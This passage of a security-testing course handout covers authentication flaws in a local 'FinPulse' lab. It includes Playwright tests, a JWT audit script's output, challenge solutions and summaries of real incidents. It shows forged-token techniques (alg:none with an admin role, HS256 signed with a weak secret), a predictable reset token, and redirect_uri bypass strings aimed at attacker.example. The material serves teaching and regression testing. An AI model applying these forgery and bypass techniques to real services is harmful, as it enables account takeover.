  expect((await request.post('/api/v1/auth/reset', { data: { token: newer, newPassword: 'Alpha#2026-Reset-01' } })).status()).toBe(200);
  const again = await request.post('/api/v1/auth/reset', { data: { token: older, newPassword: 'Alpha#2026-Reset-02' } });
  expect(again.status()).toBe(400);
  expect(await again.json()).toEqual({ error: 'invalid_token', message: 'Reset token is invalid or expired' });
});
```

Running them:

```bash
cd security-tests
npx playwright test tests/s3 --project=secure        # 21/21 green, including the three FP-SEC-306 tests
npx playwright test tests/s3 --project=vulnerable    # 17 expected failures (the findings) + 4 passed tests
```

The real CI results, on commit `175f143`: the `secure` project has 21/21 S3 tests passed (security-gates, run 48085329083; 239/239 for the whole suite), and the `vulnerable` project has 17 expected failures and 4 passed tests (vulnerable-demo, run 48085329363; 0 unexpected results). The 4 tests that pass in vulnerable mode too are the ones that check a behaviour that is correct even there: `jti` rotation, the 900-second lifetime, the HS256 signature of the modified payload and clearing the cookie on logout. The CI runs cited in this session:

```text
# transcripts – the output of every lab block (lab v4, commit 175f143)
https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329303
# security-gates – Playwright vs SECURE 239/239, ZAP 0 FAIL / 0 WARN
https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083
# vulnerable-demo – Playwright vs VULNERABLE: 180 expected failures, 0 unexpected
https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329363
# transcripts v3 (superseded) – the initial FP-SEC-306 evidence (RT1 -> HTTP 200)
https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48079511564
```

> 💡 Did you know? Authentication tests must **not** run in parallel against the same lab instance: a rate-limiting test that sends 5 wrong passwords for Vera would block Vera's login in the neighbouring test. That is why `playwright.config.ts` has `workers: 1` and every test starts with `lab.reset()`. On a real staging environment, use dedicated accounts for the limiting tests and do not mix them with the accounts of the functional tests.

::: info 🧪 FinPulse Lab: the automated JWT audit, vulnerable vs. secure
`examples/s3/tools/jwt_audit.sh` takes a legitimate token and a protected route, builds six forged tokens (`alg:none`, `alg:NONE`, modified payload, HS256 with `secret`, expired token, other audience) and ends with exit code `1` if any of them is accepted, so that it can stop a CI job.

```console
# CI 48085329303 · vulnerable · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026')

qa@finpulse-lab:~$ bash tools/jwt_audit.sh "http://localhost:3000" "$VERA" \
  /api/v1/admin/users; echo "exit code: $?"
check (/api/v1/admin/users)          status
alg none + role admin                200  ACCEPTED → finding
alg NONE (upper case)                200  ACCEPTED → finding
payload changed, original sig        401  OK
HS256 signed with 'secret'           200  ACCEPTED → finding
expired 1h ago, signed 'secret'      200  ACCEPTED → finding
other audience, signed 'secret'      200  ACCEPTED → finding
exit code: 1
```

The same audit against the secure mode:

```console
# CI 48085329303 · secure · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026')

qa@finpulse-lab:~$ bash tools/jwt_audit.sh "http://localhost:3001" "$VERA" \
  /api/v1/admin/users; echo "exit code: $?"
check (/api/v1/admin/users)          status
alg none + role admin                401  OK
alg NONE (upper case)                401  OK
payload changed, original sig        401  OK
HS256 signed with 'secret'           401  OK
expired 1h ago, signed 'secret'      401  OK
other audience, signed 'secret'      401  OK
exit code: 0
```

- **Vulnerable:** five of the six tokens are accepted (`200`, `ACCEPTED → finding`); only "modified payload, original signature" gets `401`. The exit code is `1`.
- **Secure:** all get `401`, the exit code is `0`.
- **Careful with the interpretation:** in vulnerable mode, the route `/api/v1/admin/users` is reachable by **any** role (BFLA, Session 4), so Vera's expired token (with the `viewer` role) also gets `200`. The JWT audit answers the question "does the server accept the token?", not "does the user have the right?": for the second you need the Session 4 tests.
:::

### 8.4 The AI co-pilot for authentication test cases

::: info 🤖 AI Co-pilot – prompt + guardrails
AI is good at **enumerating cases**: you describe the flow and it proposes variations you had not thought of (alternative channels, events that should revoke sessions, ways to bypass limits). It is dangerous when you give it real tokens, when you accept its library options without checking the documentation or when you let it decide the severity.

**Prompt template:**

```text
You are a QA engineer specialised in authentication security (OWASP A07, ASVS 5.0 V6/V7/V9, WSTG-ATHN/SESS).
The TEST application has these routes (no real data, no tokens):
- POST /api/v1/auth/login {email,password} → JWT HS256 (15 min) + fp_session cookie
- POST /api/v1/auth/logout · POST /api/v1/auth/change-password {currentPassword,newPassword}
- POST /api/v1/auth/forgot {email} · POST /api/v1/auth/reset {token,newPassword}
JWT claims: sub, tid, role, ver, jti, iat, exp, iss, aud.
Task:
1. Build a table of NEGATIVE test cases: id, steps, expected result (code + message), WSTG, ASVS.
2. Include the events that must revoke sessions and the ways to bypass rate limiting.
3. For each case, say whether it needs 2 sessions, a test inbox or a reset between steps.
4. Do not invent library options; mark any option name with [CHECK IN THE DOCUMENTATION].
5. Do not assign severities; I compute them in the FIRST CVSS 4.0 calculator.
```

**Guardrails – what you do NOT take at face value:**

- **Real tokens and secrets:** never paste a JWT, a cookie, a HAR file or a signing secret into an AI assistant. Use lab tokens or replace the values with `<JWT>`.
- **Invented library options:** AI may suggest options that do not exist or have another name (for example for `jsonwebtoken`, `jose`, `PyJWT`). Check every name in the official documentation of the version in use.
- **"The JWT is encrypted":** a signed JWS is **not** encrypted; only JWE encrypts. If the AI says otherwise, correct it and continue with the source (RFC 7515, RFC 7519, RFC 8725).
- **Attack recipes for real services:** requests like "how do I bypass site X's rate limiting" have no place in your process; in the course you test only the lab.
- **Severity and priority** remain your and the team's decision, computed and argued.
:::

### 8.5 Recap sheet

| Topic | Remember | Quick check |
|---|---|---|
| AuthN vs. session vs. AuthZ | The proof, the memory of the proof, the decision on each request; one defect voids the links after it | Fig. 1 |
| Enumeration | Message, code, time, length, `forgot`, sign-up, lookup APIs | pairs of requests; median of timings |
| Rate limiting | `429` + `Retry-After`; the key (account, IP, account + IP) matters; the 6th attempt is blocked even with the right password | 6 wrong passwords + the right one |
| Passwords | Length and block list, no composition rules and no forced expiry | `Password123!` rejected |
| Password change | Current password + policy + revoking every session + notification | 2 sessions |
| Reset | Generic response, random token stored as a hash, single use, 15 min, e-mail only, old tokens invalidated | test inbox |
| Cookie | `HttpOnly`, `Secure`, `SameSite=Lax/Strict`, short `Max-Age`, no wide `Domain` | `Set-Cookie` at login |
| Logout | Server-side revocation, not just deleting the cookie | captured token → `401` |
| JWT | Pinned algorithm, signature with a strong secret, `exp`/`iss`/`aud`, revocation (`jti`, `ver`), role from the DB | `jwt_audit.sh` |
| MFA / OAuth | Step 2 cannot be skipped, limited single-use codes; exact `redirect_uri`, `state`, PKCE, validated `id_token` | the 5 questions in 7.2 |
| OWASP | A07:2021 Identification and Authentication Failures = A07:2025 Authentication Failures | classification in reports |

## Hands-On In-Browser FinPulse Labs 🛡️

::: tip ⚡ Instant Practice (No Docker Required)
Test FinPulse session cookie flags, login rate limiting (`429`), and JWT signature verification directly in your browser using the **Vulnerable (`:3000`) ↔ Secure (`:3001`)** toggle — or switch to **🐳 Localhost** for your local FinPulse instance.
:::

<SecurityLab id="sec-lab-s3-cookies" />

<SecurityLab id="sec-lab-s3-ratelimit" />

<SecurityLab id="sec-lab-s3-jwt" />

## Chapter 9: Interactive challenges and the practical mission 🎮

::: info 🧠 Perspective
The challenges below are the ones on the Session 3 page of the QualiAdept LMS (the interactive challenge component): you choose the answer, press **Check** and get the explanation right away. Your progress is saved by the challenge **ID**. Try each challenge before reading the solution in the Appendix: most of them have a plausible distractor, built from the mistakes testers make most often when they start.
:::

> 💡 Did you know? The challenges are ordered progressively: 9.1–9.4 are Easy, 9.5–9.11 Medium, 9.12–9.15 Advanced. Read the explanation to the end; don't stop at the green colour: the "Solved" badge shows you ticked the challenge, not that you understood it.

### 9.1 Which Attack Is It and Which Limit Stops It?

<InteractiveChallenge id="sec-s3-8" />

### 9.2 Standard HTTP Status for Rate Limiting (Anti Brute-Force)

<InteractiveChallenge id="sec-s3-3" />

### 9.3 Auditing Session Cookie Flags

<InteractiveChallenge id="sec-s3-2" />

### 9.4 Which Algorithm Does This JWT Header Declare?

<InteractiveChallenge id="sec-s3-9" />

### 9.5 Which Observations Are Authentication Defects?

<InteractiveChallenge id="sec-s3-5" />

### 9.6 Which New Passwords Does the Secure FinPulse Policy Reject?

<InteractiveChallenge id="sec-s3-10" />

### 9.7 Which JWT Claim Revokes Every Session on Password Change?

<InteractiveChallenge id="sec-s3-13" />

### 9.8 Where Is the Account Key in This HTTP Exchange?

<InteractiveChallenge id="sec-s3-11" />

### 9.9 Verifying True Server-Side Session Revocation

<InteractiveChallenge id="sec-s3-1" />

### 9.10 Code Review: the Logout Handler

<InteractiveChallenge id="sec-s3-6" />

### 9.11 Why Should This JWT Have Been Rejected?

<InteractiveChallenge id="sec-s3-4" />

### 9.12 RS256 → HS256 Confusion: Which Step Stops It?

<InteractiveChallenge id="sec-s3-12" />

### 9.13 The JWT Tampering Test, in Order

<InteractiveChallenge id="sec-s3-7" />

### 9.14 Short Token + Rotated Refresh: What Is Broken After Logout?

<InteractiveChallenge id="sec-s3-15" />

### 9.15 The OAuth Callback That Accepts Any Redirect

<InteractiveChallenge id="sec-s3-14" />

### 9.16 The practical mission: "The authentication audit" for the FinPulse release candidate

The FinPulse team is preparing the release of the secure version and asks for your sign-off on the authentication area. You work **only** on the local lab, in both modes.

1. Run the matrix AU-01…AU-16 against `http://localhost:3000` and `http://localhost:3001` and fill in the result columns with your evidence (the exact request, the relevant status and body, shortened tokens).
2. Write complete reports (in the QualiAdept format) for **three** findings from register 8.1 that have no complete report in the handout: FP-SEC-303, FP-SEC-304 and FP-SEC-306. The FP-SEC-306 report covers the whole lifecycle: the initial evidence (`RT1 → 200`, run 48079511564), the fix (commit `175f143`) and the **Retest** section with the new evidence (`RT1 → 400`, run 48085329303) and the status "fixed (verified)". Compute the scores in the FIRST calculator and explain every vector value that is not obvious.
3. Write a Playwright test in `security-tests/tests/s3/` for AU-10 (older reset tokens invalidated), marked with `knownVulnerability(labMode, 'FP-SEC-306 …')`: green in the `secure` project, expected failure in `vulnerable`. Add at least one retest for a variant the fix had to cover (a new link issued without a reset, or the password change).
4. Review the fix in commit `175f143` (`invalidateResetTokens` in `lab/src/routes/auth.js`): in three lines, say where it is called, which data structure it changes and which test in `session-hardening.spec.ts` proves each call. Note what would have stayed uncovered if the tokens had been invalidated only on `reset`.
5. **Bonus:** extend `jwt_audit.sh` with two more checks of your choice (for example a token without `exp`, a token with a wrong `iss`, a token with an unexpected `kid` in the header) and run it against both modes.

**Acceptance criteria of the mission:**

- every row of the matrix has evidence from both modes, and the differences are explained (why AU-02 "passes" in vulnerable mode, why AU-12 passes in both modes, what changed for AU-10 between the first run and the retest);
- the reports have the OWASP 2021 **and** 2025 classification, CWE, WSTG, ASVS, a complete CVSS 4.0 vector and a concrete remediation; the FP-SEC-306 report has its Retest section filled in with evidence;
- the AU-10 test passes in the `secure` project, is reported as "expected to fail" in the `vulnerable` project with `FP-SEC-306` in the message, and is not marked `skip` in either project;
- no real token and no request outside the local lab; the tokens in the reports are shortened (`eyJhbGciOi…`).

## Bonus Chapter: Three real authentication incidents 📰

::: info 🧠 Perspective
The three incidents below cover, in turn, the three big themes of the session: **token verification** (JWT libraries that believed the header), **attempt limiting** (a 6-digit code and a limit per IP only) and **enumeration** (an API that told whom an e-mail belonged to). None of them needed a stolen password.
:::

### B.1 The JWT libraries (2015): "alg: none" and algorithm confusion

On 31 March 2015, researcher **Tim McLean** published on the Auth0 blog the article *Critical vulnerabilities in JSON Web Token libraries*. Analysing several popular JWT libraries from different ecosystems (Node.js, PHP, Python, Ruby, Java and others), he showed two serious patterns. First: some libraries treated a token with `"alg":"none"` as **valid**, although it had no signature, so anyone could write their own payload. Second, more subtle: libraries that let the header choose the algorithm could be tricked into verifying an **HS256** token using the server's **public RSA key** as the HMAC secret. The public key is, by definition, public, so the attacker could sign anything. The affected libraries were fixed (for example, for Node.js `jsonwebtoken` the problem is recorded as CVE-2015-9235), and the central recommendation, that the server pins the expected algorithm, later made it into **RFC 8725 – JSON Web Token Best Current Practices** (2020).

**The lesson for QA:** the negative tests in 6.4 and `jwt_audit.sh` are not "pentest tests", but **regression tests** for a dependency: run them on every update of the JWT library or of its configuration, because that is exactly where the problems come back. And always check the two historical patterns: `none` in every spelling and an HS256 token signed with the public key, where the server uses RS256.

### B.2 Instagram (2019): a 6-digit code, a per-IP limit and thousands of IPs

In July 2019, researcher **Laxman Muthiyah** described how the password recovery flow of the Instagram mobile app, based on a **6-digit** code sent to the phone and valid for **10 minutes**, could be brute-forced. Instagram limited the number of attempts, but the limit was applied **per IP address**, and sending the requests **concurrently** allowed more attempts before the limit kicked in. According to his estimates, by distributing the attempts over a few thousand IPs (easy to rent from a cloud provider, for an estimated cost of around 150 dollars), an attacker could have covered the million codes within the 10-minute window and taken over the account. Facebook fixed the problem and awarded him a **30,000-dollar** bounty through its bug bounty programme.

**The lesson for QA:** a per-IP limit does not protect a secret with a small search space. For any short code (reset, OTP, MFA), the acceptance test is "after N wrong attempts (3–5), the **code** is invalidated", whatever the number of IPs the requests come from. And test **parallel requests** (Session 7): a limit that is checked and incremented in two separate steps can be exceeded by requests arriving in the same millisecond.

### B.3 Twitter (2021–2022): account enumeration by e-mail and phone

In January 2022, a researcher reported through Twitter's bug bounty programme (on HackerOne) that one of the platform's APIs answered, for an e-mail address or a phone number submitted by anyone, with the **associated Twitter account**, even if the user had turned off, in the privacy settings, the option of being found by e-mail or phone. Twitter later explained that the defect had been introduced by a code update in June 2021 and fixed it after the report. In July 2022, a data set of about **5.4 million** accounts, built by exploiting this problem before the fix, was put up for sale on a forum; Twitter confirmed the incident in August 2022. Combining the public account data with private e-mail addresses and phone numbers exposed pseudonymous accounts in particular.

![Photo 6 — Twitter's headquarters in San Francisco](/images/sessions/security-testing-owasp/photos/sec_s3_twitter.jpg)
<span class="image-caption">**Photo 6** — Twitter's headquarters in San Francisco, in 2022. A single different API response ("this e-mail belongs to account X"), repeated millions of times, became a data set of millions of identities. Source: osunpokeh, Wikimedia Commons, licence CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:TwitterHeadquarters2022.jpg).</span>

**The lesson for QA:** enumeration does not live only in the login form. Any feature that receives an identifier and answers differently depending on whether it exists (friend search, username availability, contact import, `forgot`) belongs to test AU-01/AU-08, including with the user's privacy settings switched on. It is the same family of problems as the Snapchat incident in Session 1: a useful API, called too many times.

::: info 🧪 Reflection exercise
For each incident, write the regression test that would have caught it, in the format of matrix 8.2 (ID, check, how you test, WSTG, expected result). Then choose the incident for which the test would have been the hardest to automate in CI and explain why (hint: think about what each test needs: a single token, thousands of requests or real user data).
:::

## Appendix: Solutions and hints

### Solutions to the interactive challenges (Chapter 9)

#### Challenge 9.1 – Which Attack Is It and Which Limit Stops It? (`sec-s3-8`)

**Correct answer:** B) Password spraying: the per-account limit never fires; you need a per-IP/network limit and MFA.

**Explanation:** B – correct: one common password tried against many accounts is password spraying. Each `email|IP` key has a single failure, so the per-account limit never fires. A per-IP/network limit, global pattern detection and MFA are what protect you. A – wrong: brute force means many passwords against ONE account, which is exactly what the current limit stops. C – wrong: credential stuffing uses real e-mail+password pairs from other breaches, not the same password everywhere (a breached-password check helps, but it is not the only measure). D – wrong: no codes are involved. E – wrong: the pattern (same password, different accounts, one IP) is typical of automation. In the report always state the KEY you tested and the scenario that remains uncovered.

#### Challenge 9.2 – Standard HTTP Status for Rate Limiting (Anti Brute-Force) (`sec-s3-3`)

**Accepted answers:** `429`, `429 too many requests`, `http 429`, `status 429`, `http/1.1 429 too many requests`, `http 429 too many requests`

**Explanation:** `429 Too Many Requests` (RFC 6585), ideally with a `Retry-After` header, confirms the login endpoint throttles brute force and credential stuffing. In FinPulse SECURE, after 5 failed attempts within 60 s for the same email + IP pair, the response is `429` with `Retry-After: 60`. `401` only means "wrong password" and proves no limit exists. A `403` or a `200` with an error message is not the standard signal for clients and monitoring.

#### Challenge 9.3 – Auditing Session Cookie Flags (`sec-s3-2`)

**Correct answer:** A + B + C

**Explanation:** A, B, C – correct. `HttpOnly` stops an XSS from reading the cookie via `document.cookie`. `Secure` sends it over HTTPS only. `SameSite=Lax`/`Strict` withholds it from cross-site POST requests, the first line of defence against CSRF (S6). D – wrong: a 10-year session means a stolen cookie stays usable for years. Correct is a short idle timeout, a bounded absolute lifetime and server-side revocation on logout and password change (WSTG-SESS-02, WSTG-SESS-07).

#### Challenge 9.4 – Which Algorithm Does This JWT Header Declare? (`sec-s3-9`)

**Accepted answers:** `none`, `"none"`, `alg:none`, `alg: none`, `"alg":"none"`

**Explanation:** `none` – the decoded header is `{"alg":"none","typ":"JWT"}` and the signature is empty (the token ends with `.`). The payload claims `role: admin` for `sub 1003` (Vera, viewer). This is the `alg: none` attack, stopped by step 2 in 6.2 (algorithms pinned on the server, `algorithms: ['HS256']`): secure FinPulse answers `401`, the vulnerable build accepts it (FP-SEC-301, 9.3 Critical). Base64url is an encoding, not encryption: anyone can read the payload. Decode locally (`base64 -d`, `jwt_part`), never on public websites. HS256 and RS256 are the legitimate algorithms, not the value in this token.

#### Challenge 9.5 – Which Observations Are Authentication Defects? (`sec-s3-5`)

**Correct answer:** A + B + C

**Explanation:** A – defect: different messages allow account enumeration (WSTG-IDNT-04). Also compare response timing. B – defect: the reset token must only go to the mailbox (lab: `GET /__lab/mailbox?to=…`). In the response, anyone can reset anyone's password (WSTG-ATHN-09). In VULNERABLE it is also predictable: `base64(email:minute)`. C – defect: reset tokens must be single-use, random (FinPulse SECURE: 32 bytes, 15 minutes, stored hashed) and short-lived. D – correct behaviour, not a defect: that is rate limiting (FinPulse SECURE). E – correct behaviour, not a defect: the generic message prevents enumeration.

#### Challenge 9.6 – Which New Passwords Does the Secure FinPulse Policy Reject? (`sec-s3-10`)

**Correct answer:** A + B + D

**Explanation:** A – correct: 10 characters (below 12) and on the block list anyway (the test account's public password). B – correct: exactly 12 characters, but on the breached list. D – correct: `FinPulse2026!` is blocked and the comparison ignores case, so the lower-case variant is rejected too. C – wrong: 33 characters and not on the list, so it is accepted. NIST 800-63B and ASVS 5.0 don't require symbols or upper case, and a long passphrase is good. E – wrong: 18 characters and not on the list, so it is accepted. Expected message: `Password must be at least 12 characters and not a commonly used password`.

#### Challenge 9.7 – Which JWT Claim Revokes Every Session on Password Change? (`sec-s3-13`)

**Accepted answers:** `ver`, `"ver"`, `ver claim`

**Explanation:** `ver` – the secure FinPulse payload is `{"sub","tid","role","ver","jti","exp","iss","aud"}` (vulnerable mode also adds `iat`). On password change or reset `tokenVersion++`, so any token carrying the old `ver` is rejected (step 6 in 6.2). A single write revokes ALL of the user's tokens. `jti` is the unique id used by the logout deny-list (revokes ONE token), `exp` is the expiry, `sub` is the user, and `tokenVersion` is the database field, not the claim. The three mandatory controls on password change (3.2): current password, policy and session revocation (plus the e-mail notification).

#### Challenge 9.8 – Where Is the Account Key in This HTTP Exchange? (`sec-s3-11`)

**Correct answer:** Line 6: `{"message":"Reset link sent","debugToken":"YWxpY2VAYWxwaGEuZmlucHVsc2UudGVzdDoyOTk0NTQwMA=="}`

**Explanation:** Line 6: the reset token is right there in the API response (`debugToken`), and decoded from Base64 it is `alice@alpha.finpulse.test:29945400`, i.e. e-mail + Unix minute (2026-12-08 10:00 UTC). It is predictable, never expires and can be reused (FP-SEC-302, 9.3 Critical). With it, `POST /api/v1/auth/reset` changes the password. The correct flow (4.1): an identical response for any e-mail (`If the account exists, a reset link was sent`), a 32-random-byte token (64 hex), stored on the server only as SHA-256, single use, valid 15 minutes, delivered only by e-mail (in the lab: `GET /__lab/mailbox`). Lines 1–5 are a normal request and normal headers.

#### Challenge 9.9 – Verifying True Server-Side Session Revocation (`sec-s3-1`)

**Correct answer:**

1. Sign in on staging and capture the `Authorization` header or session cookie from DevTools
2. Trigger Sign Out in the UI and confirm redirect to the login screen
3. Replay a protected endpoint (`GET /api/v1/workspace`) in Postman/curl with the captured credential
4. Confirm the server rejects it with `401 Unauthorized` (any `200 OK` is a security defect)

**Explanation:** Clearing `localStorage` in the browser does not revoke access if the backend still honors the previously issued token.

#### Challenge 9.10 – Code Review: the Logout Handler (`sec-s3-6`)

**Correct answer:** A) It revokes nothing server-side: a captured token stays valid until `exp`.

**Explanation:** A – correct: clearing the cookie only affects the browser. A token already captured (from DevTools, a log, a HAR file) still works. FinPulse SECURE adds the `jti` to a revocation list and `requireAuth` returns `401` "Token revoked" (the test in `sec-s3-1`). B – wrong: headers are set before the body is sent, so the order in the code is fine. C – wrong: a `GET` logout can be triggered cross-site (logout CSRF), so `POST` is right. D – wrong: `*` has nothing to do with revocation and doesn't even work with credentials.

#### Challenge 9.11 – Why Should This JWT Have Been Rejected? (`sec-s3-4`)

**Correct answer:** Line 1: `HEADER    {"alg":"none","typ":"JWT"}`

**Explanation:** Line 1: `alg: none` means an unsigned token. If the server accepts it, anyone can write their own payload (e.g. `"role":"admin"`) – CWE-347, WSTG-SESS-10, the 2015 JWT library issue. Fix (FinPulse SECURE): pin the algorithm server-side (`algorithms: ['HS256']` with a 64-byte random secret, or RS256), reject `none`, validate `exp`/`iss`/`aud`, and read the role from the database. Lines 2–4 are normal claims (15-minute expiry, correct issuer/audience). Line 5 is only the consequence: the 200 is the evidence for the report.

#### Challenge 9.12 – RS256 → HS256 Confusion: Which Step Stops It? (`sec-s3-12`)

**Correct answer:** A) The algorithm pinned on the server (`algorithms: ['RS256']`).

**Explanation:** A – correct: step 2 in 6.2. If the library picks the algorithm from the header, it "correctly" verifies an HMAC signature made with a public key everyone knows. With the algorithm list pinned on the server, the HS256 token is rejected with `401`. B – wrong: the server does not use an HS256 secret, and the problem is that it accepts the attacker's algorithm. C – wrong: `exp` (step 4) has nothing to do with the forged signature. D – wrong: encryption hides content but does not prevent forgery. E – wrong: the new key would still be public, so the attack would continue. The same step also stops `alg: none` (and its `None`/`NONE` variants).

#### Challenge 9.13 – The JWT Tampering Test, in Order (`sec-s3-7`)

**Correct answer:**

1. Log in as `viewer_user` (`vera@alpha.finpulse.test`) and copy the JWT from the `POST /api/v1/auth/login` response
2. Decode header and payload locally (base64url), without pasting the token into an external website
3. Build the tampered token: header `{"alg":"none"}`, payload with `"role":"admin"`, empty signature (token ending in `.`)
4. Send `GET /api/v1/admin/users` with `Authorization: Bearer <tampered token>`
5. Compare: SECURE must return `401 Unauthorized`; a `200` in VULNERABLE is a Critical bug, reported with both responses

**Explanation:** Legitimate token → local decoding (a JWT contains personal data, never paste it into online tools) → tampering (`alg:none` + role) → request to an admin route → VULNERABLE vs SECURE comparison. Use the same pattern for `exp` (an expired token must return `401`) and for an HS256 signature with the weak `secret` (S2: `/.env`). Fix: pinned algorithm, `exp`/`iss`/`aud` validated, role read from the database, not from the token.

#### Challenge 9.14 – Short Token + Rotated Refresh: What Is Broken After Logout? (`sec-s3-15`)

**Correct answer:** C) At +30 min the same access token is still accepted on `GET /api/v1/profile`.

**Explanation:** C – defect: after 30 minutes the 10-minute access token should have expired. If it is still accepted, `exp` is not checked (step 4 in 6.2), so the token is valid forever (like FP-SEC-303). A – accepted by design: with model 3 the access token lives a few more minutes after logout. Document the window, but it is not a bug. B – correct behaviour: logout revokes the refresh token. D – correct behaviour: reuse of a rotated refresh token signals theft, so the family is revoked. E – correct behaviour, but not enough on its own: removing the cookie in the browser revokes nothing on the server. The difference from a stateful session (1.2): there, logout deletes the server row and the effect is immediate.

#### Challenge 9.15 – The OAuth Callback That Accepts Any Redirect (`sec-s3-14`)

**Correct answer:** Line 2: `if (!req.query.redirect_uri.startsWith(client.redirectUri)) return res.status(400).end();`

**Explanation:** Line 2: `startsWith` is not an exact check. `https://app.finpulse.example/cb.attacker.example/x` or `https://app.finpulse.example/cb@attacker.example` may pass, and the authorisation code goes to the attacker (account takeover via SSO). The rule from 7.1: `redirect_uri` compared EXACTLY with the registered values. Lines 3–4 are right (`state` against CSRF, PKCE for public clients). The client also checks that `state` is the one it sent. Line 5 binds the code to the `code_challenge`. Line 6 is safe ONLY after an exact check on line 2. The same "starts with / ends with" trap appears in CORS (S2).

### The reflection exercises – hints

- **Chapter 2 (the 6-digit code):** 1,000,000 codes in 10 minutes means 100,000 attempts per minute; at 200 attempts per minute per IP, the attacker needs at least **500 IPs** (not counting lost requests). The limit that makes the attack impossible whatever the number of IPs is **invalidating the code after 3–5 wrong attempts** (plus the per-account limit); with 5 attempts per code, the probability of guessing is 5 in a million.
- **Bonus (the regression tests):** B.1 → AU-15 (`jwt_audit.sh` + an HS256 case signed with the public key, if the server uses RS256); B.2 → a new row "the reset code is invalidated after 5 wrong attempts, including in parallel"; B.3 → AU-01/AU-08 extended to the contact lookup API, with the privacy setting on. The hardest to automate in CI is B.2: it needs many requests, controlled parallelism and an environment that is not protected by other limits (a WAF) that would mask the result; it runs rarely, on a dedicated environment.

### The practical mission – reference results of the matrix

The expected results are those in the "FinPulse vuln" and "FinPulse secure" columns of table 8.2. The points the student must explain: AU-02 "passes" in vulnerable mode only because MD5 is fast; AU-12 passes in both modes; AU-15 has a single rejected case in vulnerable mode (modified payload with the original signature); AU-10 passes in secure mode after the FP-SEC-306 fix in lab v4 (on the first run, run 48079511564, it failed: `RT1 → 200`).

### The practical mission – the FP-SEC-306 fix (commit `175f143`)

The real fix in `lab/src/routes/auth.js` (secure mode): the function `invalidateResetTokens(userId)` deletes every entry with the same `userId` from `state.resetTokens`. It is called (1) on `POST /auth/forgot`, **before** the new token is stored, so only the newest link is valid (the test "issuing a new reset link invalidates the older one"); (2) on a successful `POST /auth/reset`, so the used token and any other outstanding token die together (the mission test); (3) on a successful `POST /auth/change-password`, next to `tokenVersion++` (the test "a password change invalidates every outstanding reset link"). The e-mails stay in the inbox, but their links no longer work. A fix only on `reset` would have left two variants open: an old link used **before** the new one, and a link issued before a password change. An equivalent alternative: the reset token carries the current `tokenVersion` value and is accepted only if it has not changed in the meantime.

### The practical mission – the reference solution for the Playwright tests

The complete file `security-tests/tests/s3/session-hardening.spec.ts` (the last three tests are the mission ones: the AU-10 test and the two FP-SEC-306 retests):

```typescript
import type { APIRequestContext } from '@playwright/test';
import { test, expect, knownVulnerability, USERS, bearer, forgeJwt, setCookies } from '../../lib/fixtures';

// S3 – extra checks from the handout (Session 3, chapters 2, 4, 5, 6 and the mission)
// WSTG-SESS-03 (fixation / rotation), WSTG-SESS-07 (timeout), WSTG-ATHN-03 (lockout), WSTG-ATHN-09 (reset), WSTG-SESS-10 (JWT)
const claims = (jwt: string): Record<string, unknown> =>
  JSON.parse(Buffer.from(jwt.split('.')[1], 'base64url').toString('utf8'));

test.describe('S3 · session hardening (handout extras)', () => {
  test.beforeEach(async ({ lab }) => lab.reset());

  test('every login issues a new token id (jti) – no session fixation', async ({ lab }) => {
    const a = claims(await lab.login(USERS.alice));
    const b = claims(await lab.login(USERS.alice));
    expect(a.jti).toBeTruthy();
    expect(a.jti).not.toEqual(b.jti);
  });

  test('access token lifetime is 15 minutes (exp ≈ now + 900 s)', async ({ lab }) => {
    // the secure build signs with jsonwebtoken { noTimestamp: true } → no "iat" claim, so we compare exp with the clock
    const c = claims(await lab.login(USERS.alice));
    const left = Number(c.exp) - Math.floor(Date.now() / 1000);
    expect(left).toBeGreaterThan(870);
    expect(left).toBeLessThanOrEqual(900);
    expect(c).toMatchObject({ iss: 'finpulse', aud: 'finpulse-api', sub: '1001' });
  });

  test('a tampered payload with the original signature is rejected', async ({ lab, request }) => {
    // passes in BOTH modes: the vulnerable build checks HS256 signatures – the bugs are alg "none" and the weak secret
    const token = await lab.login(USERS.vera);
    const [h, , s] = token.split('.');
    const forged = { ...claims(token), role: 'admin' };
    const tampered = `${h}.${Buffer.from(JSON.stringify(forged)).toString('base64url')}.${s}`;
    const r = await request.get('/api/v1/admin/users', { headers: bearer(tampered) });
    expect(r.status()).toBe(401);
  });

  test('a token for a user that does not exist is rejected', async ({ request, labMode }) => {
    knownVulnerability(labMode, 'A07 claims trusted without a DB user ("ghost" admin)');
    const ghost = forgeJwt({ sub: '9999', tid: 't-beta', role: 'admin' }, 'none');
    const r = await request.get('/api/v1/admin/users', { headers: bearer(ghost) });
    expect(r.status()).toBe(401);
  });

  test('rate limit cannot be bypassed by changing the e-mail letter case', async ({ lab, labMode }) => {
    knownVulnerability(labMode, 'A07 no rate limiting');
    for (let i = 1; i <= 5; i += 1) {
      expect((await lab.loginResponse(USERS.vera.email, `wrong-${i}`)).status()).toBe(401);
    }
    const r = await lab.loginResponse(USERS.vera.email.toUpperCase(), USERS.vera.password);
    expect(r.status()).toBe(429);
  });

  test('logout clears the session cookie', async ({ lab, request }) => {
    const token = await lab.login(USERS.alice);
    const r = await request.post('/api/v1/auth/logout', { headers: bearer(token) });
    expect(r.status()).toBe(200);
    const cleared = setCookies(r).find((c) => c.startsWith('fp_session=')) ?? '';
    expect(cleared).toMatch(/^fp_session=;/);
    expect(cleared).toContain('Expires=Thu, 01 Jan 1970');
  });

  // FP-SEC-306 (found in S3, FIXED in lab v4): a user has at most one valid reset link. Tokens are taken from the lab
  // mailbox (secure) or from the debugToken of the response (vulnerable: base64(email:minute) – reusable, never expires),
  // so the vulnerable project fails on the real finding, not on a missing mailbox.
  const resetTokens = async (request: APIRequestContext, count: number): Promise<string[]> => {
    const debug: string[] = [];
    for (let i = 0; i < count; i += 1) {
      const r = await request.post('/api/v1/auth/forgot', { data: { email: USERS.alice.email } });
      const b = await r.json();
      if (b.debugToken) debug.push(b.debugToken);
    }
    if (debug.length) return debug;
    const mail = await (await request.get(`/__lab/mailbox?to=${encodeURIComponent(USERS.alice.email)}`)).json();
    return mail.messages.map((m: { token: string }) => m.token);
  };

  test('mission: an older reset link stops working once the password was reset', async ({ request, labMode }) => {
